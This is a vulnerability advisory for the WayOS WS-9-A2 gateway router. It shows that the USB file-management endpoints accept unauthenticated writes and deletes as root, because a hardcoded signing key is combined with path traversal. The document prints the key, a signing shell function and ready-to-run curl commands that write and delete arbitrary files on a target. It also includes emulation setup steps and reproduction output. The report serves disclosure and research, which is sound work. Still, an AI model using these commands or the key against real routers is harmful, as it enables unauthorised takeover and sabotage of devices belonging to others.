# WayOS WS-9-A2 Intelligent Gateway

- Vendor: Shenzhen WayOS Technology (维盟)
- Product: WS-9-A2 Intelligent Gateway / Multi-WAN Router (`jhttpd`, 80/tcp)
- Firmware Version: 23.04.07V (built 2023-04-08 04:25:06, SVN 83325, image `WS_9_A2-23.04.07V-vue-aiv3.trx`); same-lineage static hits: WSR-340 23.06.17V, FBM-220G 23.10.12V; WF-800P B1 23.10.12V not hit (another branch)
- Vulnerability Type: Use of Hard-coded Cryptographic Key (CWE-798) + Missing Authentication for Critical Function (CWE-306) + Path Traversal (CWE-22) — unauthenticated arbitrary file write/delete as root

## Overview

The USB file-management endpoints of WayOS WS-9-A2 — `POST /upload_manage/upload.htm` (write) and `GET /upload_manage/delete.htm` (delete) — have **no session or identity authentication whatsoever**. The only gate is a `sign` parameter computed as `sign = UPPER(MD5(filename + "<key>"))`, where the key `d1d7855dc37411e387c300163e0c16e5` is **hardcoded in the `jhttpd` binary** (virtual address `0x6479A0`) and recomputable offline by anyone with the publicly downloadable firmware. Worse, `filename` is not filtered at all — it is passed straight into `snprintf(buf, 512, "/tmp/mnt/sda1/upload/%s", filename)`, so `..` escapes the upload directory. A fully unauthenticated attacker writes/deletes arbitrary files as root:

`curl -s -X POST "http://<target>/upload_manage/upload.htm?filename=../pwn.txt&sign=$(printf '%s' '../pwn.txtd1d7855dc37411e387c300163e0c16e5' | md5sum | cut -d' ' -f1 | tr 'a-f' 'A-F')" -F "file=@payload.bin"`

## Vulnerability Details

### Signature and delete chain (`delete.htm`, handler `0x4a2544`)

```
0x4a25e8  $s7 = httpd_get_parm(conn, "filename")
0x4a2604  $s2 = httpd_get_parm(conn, "sign")
0x4a2624  $v0 = 0x640000 + 31136 = 0x6479A0        ; "d1d7855dc37411e387c300163e0c16e5" <- hardcoded key
0x4a2648  snprintf(buf512, 512, "%s%s", filename, KEY)
0x4a2658  MD5Init / MD5Update(ctx, buf512, 511) / MD5Final
0x4a26e0  snprintf(hex64, 64, "%02X%02X...")       ; UPPERCASE hex
0x4a273c  strcmp($s2, hex64) -> beq v0,zero,0x4a27f4 ; equal = pass
0x4a2750  __GET_LANG_TEXT(...)                     ; not equal -> "签名错误"
0x4a27f4  snprintf(buf512, 512, "/tmp/mnt/sda1/upload/%s", filename)  ; no ".." filtering
0x4a2828  unlink(buf512)
```

`upload.htm` (handler `0x49fdac`) uses the identical algorithm (`0x4a0058` has the same unfiltered `snprintf`). The sibling `list.htm` in the same directory **does** call `strstr(path, "..")` to block traversal while these two lack it — proving an omission, not a design decision. The firmware's bundled front-end uses the **authenticated** `upload2.htm`/`delete2.htm` (failure returns `"操作失败,权限不够!"`); the unauthenticated pair is a legacy/parallel API whose server side remains online — a classic "client retired, server gate worthless" attack surface.

**Root cause**: ① the signing key is hardcoded in the firmware and offline-recomputable, voiding the signature (CWE-798 → CWE-306); ② `filename` is unfiltered, so `..` traverses out of the upload directory (CWE-22); ③ the endpoints have no session authentication (CWE-306).

**Key pitfalls**: ① `sign` must be **all-uppercase hex** (the server formats with `%02X`); raw lowercase `md5sum` output always falls into the `"签名错误"` branch. ② the response uses `charset=gb2312`, so pipe through `| iconv -f gb2312 -t utf-8`. ③ the traversal write needs the target directory to exist — `mkdir -p /tmp/mnt/sda1/upload/` first.

## Proof of Concept

Everything needed is included below — environment setup, the signing function, and all attack commands. No external files are required.

### Environment setup (self-contained)

Firmware: `WS_9_A2-23.04.07V-vue-aiv3.trx` (Ralink MT7621, MIPS32 LE O32). The ELF has `e_flags = 0x70001007` (labeled MIPS64R2 but actually O32), which a 32-bit malta kernel rejects with a full panic, so use `qemu-user` user-mode emulation. All commands below run on the analysis host.

```bash
# 1. Unpack firmware: LZMA-alone stream at .trx offset 0x513000
mkdir -p /home/iotsec-zone/wr
python3 -c "import lzma;d=open('WS_9_A2-23.04.07V-vue-aiv3.trx','rb').read();\
open('/home/iotsec-zone/wr/ws9a2.rootfs','wb').write(lzma.LZMADecompressor(format=lzma.FORMAT_ALONE).decompress(d[0x513000:],80_000_000))"

# 2. Network namespace (host port 80 is usually occupied)
ip netns add wayos
ip netns exec wayos ip link set lo up

# 3. tar shim (jhttpd calls busybox tar; without it file-management branches fail early)
mkdir -p /home/iotsec-zone/wr/shim
printf '#!/bin/sh\nexec /usr/bin/qemu-mipsel -L /home/iotsec-zone/wr/ws9a2 /home/iotsec-zone/wr/ws9a2/bin/busybox tar "$@"\n' > /home/iotsec-zone/wr/shim/tar
chmod +x /home/iotsec-zone/wr/shim/tar

# 4. Prepare the USB mount point (upload landing path is /tmp/mnt/sda1/upload/)
mkdir -p /tmp/mnt/sda1/upload

# 5. Start jhttpd
ip netns exec wayos env PATH=/home/iotsec-zone/wr/shim:/usr/bin:/bin \
  nohup /usr/bin/qemu-mipsel -L /home/iotsec-zone/wr/ws9a2 /home/iotsec-zone/wr/ws9a2/usr/sbin/jhttpd >/home/iotsec-zone/wr/jh.log 2>&1 &

# 6. Poll /base.data to 200 (cold start of the file-management branch takes 10~20s)
for i in $(seq 1 40); do
  c=$(ip netns exec wayos curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1/base.data)
  [ "$c" = 200 ] && break; sleep 1
done
echo "base.data=$c"
```

Every `curl` **must** carry the `ip netns exec wayos` prefix, otherwise it hits the host nginx (fake 404). Responses use `charset=gb2312` (decode with `curl -o f && iconv -f gb2312 -t utf-8 f`). Note: this qemu-user run has no filesystem chroot isolation, so absolute paths land on the host — step 4 creates `/tmp/mnt/sda1/upload/` as a sandbox and all test files use a `zz_` prefix. Only one-level `../` traversal is validated below; never use deeper traversal here.

### Signing function (key from the public firmware)

```bash
KEY=d1d7855dc37411e387c300163e0c16e5
sign() { printf '%s' "$1$KEY" | md5sum | cut -d' ' -f1 | tr 'a-f' 'A-F'; }
sign zzz_probe.bin          # expect BDD9617D44F622435E8A08C6D903F9A6 (uppercase!)
printf 'WAYOS-CANARY-11' > /home/iotsec-zone/wr/payload.bin
```

**Step 1 — unauthenticated file write (traversing out of `upload/`)**

```bash
ip netns exec wayos curl -s -X POST "http://127.0.0.1/upload_manage/upload.htm?filename=../pwn.txt&sign=$(sign '../pwn.txt')" -F "file=@/home/iotsec-zone/wr/payload.bin"
```

Response: `{"success":true,"message":"上传成功"}`. Confirm on disk:

```bash
ls -l /tmp/mnt/sda1/pwn.txt
# expected: -rw-r--r-- 1 root root ... /tmp/mnt/sda1/pwn.txt
```

(If `ls` reports no such file, run `mkdir -p /tmp/mnt/sda1/upload/` first, then re-run the POST.)

**Step 2 — unauthenticated file delete (traversal)**

```bash
ip netns exec wayos curl -s "http://127.0.0.1/upload_manage/delete.htm?filename=../etc_config_backup&sign=$(sign '../etc_config_backup')"
```

Response: `{"success":true,"message":"删除成功"}` (target disappears). If the emulation image lacks that file, it returns `{"success":false,"message":"文件不存在"}` — this **equally proves the signature gate was passed** (it entered the file-operation branch, not `"签名错误"`), so the conclusion is unaffected.

**Step 3 — control experiment: proving the signature is a real gate**

```bash
ip netns exec wayos curl -s "http://127.0.0.1/upload_manage/delete.htm?filename=c.bin&sign=DEADBEEF"
```

Response: `{"success":false,"message":"签名错误"}`, and the control file `c.bin` remains intact.

## Impact

With no authentication at all (PR:N), the attacker writes arbitrary content to any writable path as root (I:H) and deletes arbitrary files (A:H — removing configs/scripts/certs causes denial of service); "arbitrary root write" composes into persistence and code execution. CVSS 3.1: `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = **9.1 Critical** (conservative `AV:A/...` = 8.0 High).

## Reproduction Result

qemu-user local emulation (no Cookie / auth header / token throughout):

```
KEY=d1d7855dc37411e387c300163e0c16e5
sign() { printf '%s' "$1$KEY" | md5sum | cut -d' ' -f1 | tr 'a-f' 'A-F'; }
# sign zzz_probe.bin = BDD9617D44F622435E8A08C6D903F9A6

POST /upload_manage/upload.htm?filename=zz_write_canary.txt&sign=34559D9C9159EE2374EBEF0D5D021D74
-> HTTP/1.1 200 OK
   {"success":true,"message":"上传成功"}
   $ ls -l /tmp/mnt/sda1/upload/zz_write_canary.txt
   -rw-r--r-- 1 root root 11  /tmp/mnt/sda1/upload/zz_write_canary.txt

GET /upload_manage/delete.htm?filename=zzz_probe.bin&sign=BDD9617D44F622435E8A08C6D903F9A6
-> {"success":true,"message":"删除成功"}   (file gone from disk)

# Traversal write: filename=../zz_write_out.txt -> landed one level above upload/
# Traversal delete: filename=../zz_del_out.txt -> file gone in before/after control
# Control: sign=DEADBEEF -> {"success":false,"message":"签名错误"}, control file c.bin intact
```

Unverified items: the qemu-user run had no filesystem chroot isolation, so absolute paths landed on the host — only one-level `../` traversal was validated (no deeper traversal); the "arbitrary write -> code execution" amplification was not triggered in emulation (impact assessment only); the binary comparison against CVE-2022-41489's firmware is not yet done. On a real device the path is confined to the device rootfs. Only non-destructive test files were used.
